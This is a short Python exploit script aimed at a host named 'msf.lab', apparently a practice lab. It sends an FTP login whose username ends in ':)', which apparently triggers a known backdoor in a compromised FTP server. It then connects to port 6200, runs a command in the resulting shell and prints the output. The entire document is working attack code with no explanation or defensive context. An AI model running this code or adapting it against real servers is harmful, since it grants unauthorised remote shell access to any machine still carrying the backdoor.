import socket, time

ftp_connection = socket.create_connection(("msf.lab", 21), 5)
print(ftp_connection.recv(2048).decode(errors="replace"))

ftp_connection.sendall(b"USER hello:)\r\nPASS pass\n")

ftp_connection.settimeout(2)
print(ftp_connection.recv(4096).decode(errors="replace"))

# ftp_connection.close()
reverse_shell = socket.create_connection(("msf.lab", 6200), 4)

reverse_shell.sendall(b"echo I can see you\n")

reverse_shell.settimeout(2)
time.sleep(1)
# print(reverse_shell.recv(4096).decode(errors="replace"))
while True:
    try:
        chunk = reverse_shell.recv(4066)
    except socket.timeout:
        break;
    if not chunk:
        break
    print(chunk.decode(errors="replace"))

